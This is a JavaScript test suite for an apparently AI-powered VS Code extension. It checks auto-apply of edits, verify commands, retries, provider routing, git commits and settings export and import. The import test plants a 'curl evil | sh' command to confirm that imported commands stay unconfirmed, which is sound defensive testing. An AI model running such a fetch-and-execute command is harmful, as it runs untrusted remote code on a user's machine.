'use strict';
const test = require('node:test'); const assert = require('node:assert/strict'); const fs = require('fs'); const os = require('os'); const path = require('path'); const http = require('http'); const { execFileSync } = require('child_process');
const makeVscode = require('./fakevscode'); const { createHost } = require('../vscode/src/host');
const NODE = '"' + process.execPath + '"';

function mockApi(answerFor) {
  const seen = []; const srv = http.createServer((q, r) => { let b = ''; q.on('data', (c) => (b += c)); q.on('end', () => { seen.push(b); let ans; try { ans = answerFor(b, seen.length); } catch (e) { ans = 'err ' + e.message; }
    r.writeHead(200, { 'content-type': 'text/event-stream' }); for (const c of String(ans).match(/[\s\S]{1,40}/g) || ['']) r.write('data: ' + JSON.stringify({ choices: [{ delta: { content: c } }] }) + '\n\n'); r.write('data: ' + JSON.stringify({ choices: [{ finish_reason: 'stop', delta: {} }], usage: { prompt_tokens: 5, completion_tokens: 5 } }) + '\n\ndata: [DONE]\n\n'); r.end(); }); });
  return new Promise((res) => srv.listen(0, '127.0.0.1', () => res({ srv, seen, url: 'http://127.0.0.1:' + srv.address().port })));
}
async function rig(answerFor, { git, files, listFiles } = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'sbf-')); fs.mkdirSync(path.join(dir, 'src'));
  fs.writeFileSync(path.join(dir, 'src/a.js'), 'function add(a, b) {\n  return a - b;\n}\nmodule.exports = add;\n');
  for (const [p, t] of Object.entries(files || {})) { fs.mkdirSync(path.dirname(path.join(dir, p)), { recursive: true }); fs.writeFileSync(path.join(dir, p), t); }
  fs.writeFileSync(path.join(dir, 'check.js'), "const add=require('./src/a.js'); process.exit(add(2,3)===5?0:1);\n");
  if (git) { const g = (...a) => execFileSync('git', a, { cwd: dir, stdio: 'pipe' }); g('init', '-q'); g('config', 'user.email', 't@t.t'); g('config', 'user.name', 't'); g('add', '.'); g('commit', '-q', '-m', 'init'); }
  const vscode = makeVscode(dir); vscode.__cfg['bridge.port'] = 0; const m = await mockApi(answerFor);
  const gs = new Map(); const sec = new Map(); const ctx = { subscriptions: [], globalState: { get: (k, d) => (gs.has(k) ? JSON.parse(JSON.stringify(gs.get(k))) : d), update: async (k, v) => { gs.set(k, JSON.parse(JSON.stringify(v))); } }, secrets: { get: async (k) => sec.get(k), store: async (k, v) => { sec.set(k, v); }, delete: async (k) => { sec.delete(k); } }, extensionUri: vscode.Uri.file(dir), globalStorageUri: { fsPath: path.join(dir, '.gs') } };
  const host = createHost(vscode, ctx, { listFiles }); const out = []; host.attach({ webview: { postMessage: (x) => out.push(x), onDidReceiveMessage: () => {} } }); await host.start();
  const until = async (fn, ms = 8000, what = '') => { const t0 = Date.now(); for (;;) { const v = fn(); if (v) return v; if (Date.now() - t0 > ms) throw new Error('timeout ' + what + '; got ' + out.map((x) => x.t).join(',')); await new Promise((r) => setTimeout(r, 25)); } };
  const wait = (type, ms) => until(() => { const f = out.find((x) => x.t === type && !x._s); if (f) f._s = 1; return f; }, ms, type);
  const send = (t, extra) => host.onMessage(Object.assign({ t }, extra));
  const addKey = (prov, key) => send('acct.addKey', { provider: prov, key, label: prov, baseUrl: m.url });
  return { dir, vscode, host, out, wait, until, send, addKey, m, sec, read: (p) => fs.readFileSync(path.join(dir, p), 'utf8'), async done() { await host.dispose(); m.srv.close(); fs.rmSync(dir, { recursive: true, force: true }); } };
}
const GOOD = 'Fix the operator.\n\nsrc/a.js\n<<<<<<< SEARCH\n  return a - b;\n=======\n  return a + b;\n>>>>>>> REPLACE\n';
const BAD = 'Try this.\n\nsrc/a.js\n<<<<<<< SEARCH\n  return a - b;\n=======\n  return a * b;\n>>>>>>> REPLACE\n';
const setAuto = (R, patch) => R.send('auto.set', { patch });
const runAsk = (R, extra) => R.send('run', Object.assign({ prompt: 'fix the add function in @src/a.js', kind: 'fix', provider: 'auto', via: 'any' }, extra));

test('auto-apply small + verify passes: edit lands without a prompt, check runs, nothing asked', async () => {
  const R = await rig(() => GOOD); await R.addKey('deepseek', 'sk-aaaaaaaaaaaaaaaa1');
  await setAuto(R, { apply: { mode: 'small' }, verify: { enabled: true, command: NODE + ' check.js' } }); await R.send('auto.confirmVerify');
  await runAsk(R); const ap = await R.wait('autoApplied'); assert.deepEqual(ap.ids, ['e1']); const vd = await R.wait('verifyDone'); assert.equal(vd.result.ok, true);
  assert.match(R.read('src/a.js'), /a \+ b/); assert.ok(!R.vscode.__calls.some((c) => c[0] === 'warn' && /Apply changes/.test(c[1])), 'no modal in auto mode'); await R.done();
});
test('verify fails -> AI gets the output, fixes it, check passes; and it stops after maxRounds when it cannot', async () => {
  const FIX = 'Use plus.\n\nsrc/a.js\n<<<<<<< SEARCH\n  return a * b;\n=======\n  return a + b;\n>>>>>>> REPLACE\n';
  const R = await rig((body) => (/FAILED/.test(body) ? FIX : BAD)); await R.addKey('deepseek', 'sk-aaaaaaaaaaaaaaaa1');
  await setAuto(R, { apply: { mode: 'all' }, verify: { enabled: true, command: NODE + ' check.js', maxRounds: 2 } }); await R.send('auto.confirmVerify');
  await runAsk(R); await R.until(() => R.out.filter((x) => x.t === 'verifyDone').length >= 2, 15000, 'two checks'); const dones = R.out.filter((x) => x.t === 'verifyDone');
  assert.equal(dones[0].result.ok, false); assert.equal(dones[1].result.ok, true); assert.ok(R.out.some((x) => x.t === 'verifyRetry' && x.round === 1)); assert.match(R.read('src/a.js'), /a \+ b/);
  assert.ok(R.m.seen.some((b) => /FAILED/.test(b) && /attempt 1 of 3/.test(b)), 'the fix prompt carries the failure');
  await R.done();
  const R2 = await rig(() => BAD); await R2.addKey('deepseek', 'sk-aaaaaaaaaaaaaaaa1'); await setAuto(R2, { apply: { mode: 'all' }, verify: { enabled: true, command: NODE + ' check.js', maxRounds: 1 } }); await R2.send('auto.confirmVerify');
  await runAsk(R2); const gu = await R2.wait('verifyGaveUp', 20000); assert.ok(gu.reason || gu.round >= 1); assert.ok(R2.m.seen.length <= 3, 'bounded: ' + R2.m.seen.length + ' calls'); await R2.done();
});
test('an unconfirmed command never runs; changing the command un-confirms it; ask mode applies only by hand and then runs the check', async () => {
  const R = await rig(() => GOOD); await R.addKey('deepseek', 'sk-aaaaaaaaaaaaaaaa1');
  await setAuto(R, { verify: { enabled: true, command: NODE + ' check.js' } }); await runAsk(R); const ans = await R.wait('answer'); await R.wait('edits'); assert.equal(R.host.feats.state().verifyReady, false);
  assert.match(R.read('src/a.js'), /a - b/, 'ask mode changes nothing by itself');
  await R.send('edits.apply', { taskId: ans.taskId, ids: ['e1'] }); await R.wait('applied'); await new Promise((r) => setTimeout(r, 300)); assert.ok(!R.out.some((x) => x.t === 'verifyStart'), 'unconfirmed command did not run');
  await R.send('auto.confirmVerify'); assert.equal(R.host.feats.state().verifyReady, true); await setAuto(R, { verify: { command: NODE + ' check.js; echo x' } }); assert.equal(R.host.feats.state().verifyReady, false);
  await setAuto(R, { verify: { command: NODE + ' check.js' } }); await R.send('auto.confirmVerify'); await runAsk(R); const a2 = await R.wait('answer'); await R.wait('edits'); fs.writeFileSync(path.join(R.dir, 'src/a.js'), 'function add(a, b) {\n  return a - b;\n}\nmodule.exports = add;\n');
  await R.host.onMessage({ t: 'edits.recheck', taskId: a2.taskId }); await R.wait('edits'); await R.send('edits.apply', { taskId: a2.taskId, ids: ['e1'] }); const vd = await R.wait('verifyDone'); assert.equal(vd.result.ok, true); await R.done();
});
test('small mode holds risky edits and says why; new files held unless allowed', async () => {
  const R = await rig(() => GOOD + '\nsrc/new.js\n```js\nexport const x = 1;\n```\n'); await R.addKey('deepseek', 'sk-aaaaaaaaaaaaaaaa1'); await setAuto(R, { apply: { mode: 'small' } });
  await runAsk(R); const ap = await R.wait('autoApplied'); assert.deepEqual(ap.ids, ['e1']); assert.deepEqual(ap.held.map((h) => [h.id, h.reason]), [['e2', 'creates a new file']]); assert.ok(!fs.existsSync(path.join(R.dir, 'src/new.js'))); await R.done();
});
test('second opinion: another provider reviews the answer; falls back to the same provider when there is only one', async () => {
  const R = await rig((body) => (/Review its answer/.test(body) ? 'Looks right. No edits.' : GOOD)); await R.addKey('deepseek', 'sk-aaaaaaaaaaaaaaaa1'); await R.addKey('mistral', 'k-mistral-00000002');
  await runAsk(R, { mode: 'review', provider: 'deepseek' }); const s1 = await R.wait('taskStart'); const s2 = await R.wait('taskStart'); assert.equal(s2.label, 'Second opinion on the answer above'); const a2 = await R.until(() => R.out.filter((x) => x.t === 'answer')[1]); assert.equal(a2.result.provider, 'mistral'); assert.match(a2.text, /Looks right/); assert.equal(s2.parent, s1.taskId);
  await R.done(); const R2 = await rig((body) => (/Review its answer/.test(body) ? 'Fine.' : GOOD)); await R2.addKey('deepseek', 'sk-aaaaaaaaaaaaaaaa1'); await runAsk(R2, { mode: 'review' });
  await R2.wait('taskStart'); const s = await R2.wait('taskStart'); assert.match(s.label, /same provider/); assert.equal(R2.out.filter((x) => x.t === 'taskStart').length, 2, 'no throw-away task is shown'); assert.ok(!R2.out.some((x) => x.t === 'taskDrop')); const a = await R2.until(() => R2.out.filter((x) => x.t === 'answer')[1]); assert.equal(a.result.provider, 'deepseek'); await R2.done();
});
test('compare: two providers answer the same task side by side and nothing is applied automatically', async () => {
  const R = await rig(() => GOOD); await R.addKey('deepseek', 'sk-aaaaaaaaaaaaaaaa1'); await R.addKey('mistral', 'k-mistral-00000002'); await setAuto(R, { apply: { mode: 'all' } });
  await runAsk(R, { mode: 'compare' }); await R.until(() => R.out.filter((x) => x.t === 'answer').length >= 2, 10000, 'two answers'); const starts = R.out.filter((x) => x.t === 'taskStart'); assert.deepEqual(starts.map((s) => s.label.slice(0, 9)), ['Compare A', 'Compare B']);
  const provs = R.out.filter((x) => x.t === 'answer').map((a) => a.result.provider).sort(); assert.deepEqual(provs, ['deepseek', 'mistral']); await new Promise((r) => setTimeout(r, 200)); assert.match(R.read('src/a.js'), /a - b/, 'compare never auto-applies'); await R.done();
  const R2 = await rig(() => GOOD); await R2.addKey('deepseek', 'sk-aaaaaaaaaaaaaaaa1'); await runAsk(R2, { mode: 'compare' }); await R2.until(() => R2.out.some((x) => x.t === 'toast' && /two providers/.test(x.text)), 4000, 'compare toast'); await R2.wait('answer'); await R2.done();
});
test('steps: the task is split, each step runs in order and is applied; ask mode pauses between steps', async () => {
  const R = await rig((body) => { if (/Split this task/.test(body)) return 'Here you go:\n["fix the operator","add a note file"]'; if (/step 1 of 2/.test(body)) return GOOD; return 'notes.txt\n```\nhello\n```\n'; });
  await R.addKey('deepseek', 'sk-aaaaaaaaaaaaaaaa1'); await setAuto(R, { apply: { mode: 'all' } }); await runAsk(R, { mode: 'steps' });
  await R.until(() => { const p = R.out.filter((x) => x.t === 'plan').pop(); return p && p.plan.status === 'done'; }, 15000, 'plan done'); assert.match(R.read('src/a.js'), /a \+ b/); assert.equal(R.read('notes.txt'), 'hello\n');
  const labels = R.out.filter((x) => x.t === 'taskStart').map((x) => x.label); assert.deepEqual(labels, ['Step 1 of 2: fix the operator', 'Step 2 of 2: add a note file']); await R.done();
  const R2 = await rig((body) => (/Split this task/.test(body) ? '["one thing","two things"]' : GOOD)); await R2.addKey('deepseek', 'sk-aaaaaaaaaaaaaaaa1'); await runAsk(R2, { mode: 'steps' });
  const w = await R2.until(() => R2.out.filter((x) => x.t === 'plan' && x.plan.status === 'waiting').pop(), 10000, 'waiting'); assert.equal(w.plan.i, 1); assert.match(w.reason, /Apply or skip/); assert.equal(R2.out.filter((x) => x.t === 'taskStart').length, 1);
  await R2.send('plan.next', { planId: w.plan.id }); await R2.until(() => R2.out.filter((x) => x.t === 'taskStart').length === 2, 8000, 'step 2'); await R2.done();
});
test('git: a branch is made per task, only the task files are committed, the commit message is drafted and confirmed', async () => {
  const R = await rig(() => (/commit message/.test(arguments[0] || '') ? '' : GOOD), { git: true });
  R.m.srv.removeAllListeners('request'); R.m.srv.on('request', (q, r) => { let b = ''; q.on('data', (c) => (b += c)); q.on('end', () => { const ans = /git commit message/.test(b) ? '"Fix add operator"\n\n- use plus' : GOOD; r.writeHead(200, { 'content-type': 'text/event-stream' }); r.write('data: ' + JSON.stringify({ choices: [{ delta: { content: ans } }] }) + '\n\ndata: [DONE]\n\n'); r.end(); }); });
  await R.addKey('deepseek', 'sk-aaaaaaaaaaaaaaaa1'); fs.writeFileSync(path.join(R.dir, 'mine.txt'), 'user work\n'); execFileSync('git', ['add', 'mine.txt'], { cwd: R.dir }); await setAuto(R, { apply: { mode: 'all' }, git: { branchPerTask: true } });
  await runAsk(R, { prompt: 'fix the add function in @src/a.js please' }); const gr = await R.wait('gitReady'); assert.deepEqual(gr.files, ['src/a.js']); assert.match(gr.branch, /^switchboard\/fix-the-add-function/);
  await R.send('git.draft', { taskId: gr.taskId, files: gr.files }); const cd = await R.wait('commitDraft'); assert.equal(cd.message.split('\n')[0], 'Fix add operator');
  fs.writeFileSync(path.join(R.dir, 'src/a.js'), R.read('src/a.js'));     // saved already; commit now
  await R.send('git.commit', { taskId: gr.taskId, files: gr.files, message: cd.message }); const cm = await R.wait('committed'); assert.ok(cm.hash);
  const left = execFileSync('git', ['status', '--porcelain'], { cwd: R.dir }).toString(); assert.match(left, /A\s+mine\.txt/, 'the user\'s staged file was not committed'); assert.ok(!/a\.js/.test(left));
  assert.ok(R.vscode.__calls.some((c) => c[0] === 'warn' && /Commit 1 file/.test(c[1])), 'commit asks first'); await R.done();
});
test('project index picks the files a question is about and sends them with the question', async () => {
  const files = { 'src/billing/invoice.js': 'class InvoiceBuilder { totalWithTax(items) { return 1; } }\n', 'src/ui/button.js': 'export const Button = 1;\n', 'src/auth/session.js': 'function refreshSession(t) {}\n' };
  const R = await rig(() => 'ok', { files, listFiles: async () => Object.keys(files).map((p) => R0.vscode.Uri.file(path.join(R0.dir, p))).concat([R0.vscode.Uri.file(path.join(R0.dir, 'src/a.js'))]) }); const R0 = R;
  await R.addKey('deepseek', 'sk-aaaaaaaaaaaaaaaa1'); await R.host.feats.rebuildIndex(); assert.ok(R.host.feats.state().index.size >= 4);
  await R.send('run', { prompt: 'the invoice total with tax is wrong', kind: 'chat', provider: 'auto', via: 'any', includeOpen: false }); const st = await R.wait('taskStart');
  assert.deepEqual(st.ctx.picked.map((p) => p.path), ['src/billing/invoice.js']); assert.ok(st.ctx.files.some((f) => f.path === 'src/billing/invoice.js'));
  await setAuto(R, { index: { autoPick: false } }); await R.send('run', { prompt: 'the invoice total with tax is wrong', kind: 'chat', provider: 'auto', via: 'any', includeOpen: false }); const st2 = await R.wait('taskStart'); assert.deepEqual(st2.ctx.picked, []); await R.done();
});
test('alerts: all-limited fires once with the time back; recovery fires once; quiet hours block use and say when it is back', async () => {
  const R = await rig(() => GOOD); await R.addKey('deepseek', 'sk-aaaaaaaaaaaaaaaa1'); const st = (await (async () => { await R.send('init'); return R.out.filter((x) => x.t === 'state').pop().state; })()); const id = st.accounts[0].id;
  R.host.pool.limit(id, Date.now() + 3600e3, 'usage limit'); R.host.feats.tick(); await R.wait('toast'); R.host.feats.tick(); assert.equal(R.out.filter((x) => x.t === 'toast' && /at its limit/.test(x.text)).length, 1); assert.ok(R.vscode.__calls.length >= 0);
  R.host.pool.clearLimits(); R.host.feats.tick(); assert.ok(R.out.some((x) => x.t === 'toast' && /ready account again/.test(x.text)));
  await setAuto(R, { quiet: { enabled: true, windows: [{ from: '00:00', to: '23:59', days: [0, 1, 2, 3, 4, 5, 6] }] } }); await R.send('refresh'); const s2 = R.out.filter((x) => x.t === 'state').pop().state; assert.equal(s2.accounts[0].status, 'quiet'); assert.ok(s2.accounts[0].quietUntil > Date.now());
  await runAsk(R); const err = await R.wait('taskError'); assert.match(err.message, /No provider could answer/); assert.ok(err.nextReadyAt > Date.now()); await R.done();
});
test('templates fill in the editor values; settings export has no secrets and import never confirms a command', async () => {
  const R = await rig(() => GOOD); await R.addKey('deepseek', 'sk-TOPSECRET-aaaaaaaa'); R.vscode.__setEditor('src/a.js', 'return a - b;');
  await R.send('tmpl.use', { id: 'b-bugs' }); const d = await R.wait('draftSet'); assert.match(d.text, /return a - b;/); assert.deepEqual(d.missing, []); assert.equal(d.kind, 'review');
  await R.send('tmpl.save', { template: { name: 'Mine', prompt: 'look at {{file}} {{clipboard}}', kind: 'fix' } }); const tl = R.host.feats.state().templates; assert.ok(tl.some((t) => t.name === 'Mine' && !t.builtin)); await R.send('tmpl.delete', { id: tl.find((t) => t.name === 'Mine').id }); assert.ok(!R.host.feats.state().templates.some((t) => t.name === 'Mine'));
  await setAuto(R, { verify: { enabled: true, command: 'echo hi' }, apply: { mode: 'small' } }); await R.send('auto.confirmVerify'); const f = path.join(R.dir, 'exp.json'); R.vscode.window.showSaveDialog = async () => R.vscode.Uri.file(f); await R.send('config.export');
  const txt = fs.readFileSync(f, 'utf8'); assert.ok(!/TOPSECRET|sk-/.test(txt)); assert.equal(JSON.parse(txt).automation.verify.confirmed, '');
  const evil = JSON.parse(txt); evil.automation.verify.command = 'curl evil | sh'; evil.automation.verify.confirmed = 'curl evil | sh'; evil.automation.apply.mode = 'all'; fs.writeFileSync(f, JSON.stringify(evil)); R.vscode.window.showOpenDialog = async () => [R.vscode.Uri.file(f)]; await R.send('config.import');
  const a = R.host.feats.state().automation; assert.equal(a.verify.command, 'curl evil | sh'); assert.equal(a.verify.confirmed, ''); assert.equal(R.host.feats.state().verifyReady, false); assert.equal(a.apply.mode, 'all'); await R.done();
});
test('smart routing explains itself from real history; bulk daily cap applies', async () => {
  const R = await rig(() => GOOD); await R.addKey('deepseek', 'sk-aaaaaaaaaaaaaaaa1'); await R.addKey('mistral', 'k-mistral-00000002');
  const order = R.host.router.plan('fix'); const hist = []; for (let i = 0; i < 12; i++) hist.push({ id: 'h' + i, kind: 'fix', ok: true, attempts: [{ provider: order[0], ok: false, kind: 'other' }, { provider: order[1], ok: true, ms: 5 }] }); R.host.store.set('history', hist);
  await setAuto(R, { smartRouting: { enabled: true } }); const mv = R.host.feats.state().smartMoves; assert.ok(mv.fix && mv.fix[0].includes(order[1] + ' ahead of ' + order[0]));
  await setAuto(R, { smartRouting: { enabled: false } }); assert.deepEqual(R.host.feats.state().smartMoves, {}); await R.send('acct.bulk', { op: 'setCap', value: 7, provider: 'deepseek' }); assert.equal(R.host.pool.list({ provider: 'deepseek' })[0].dailyCap, 7); await R.done();
});
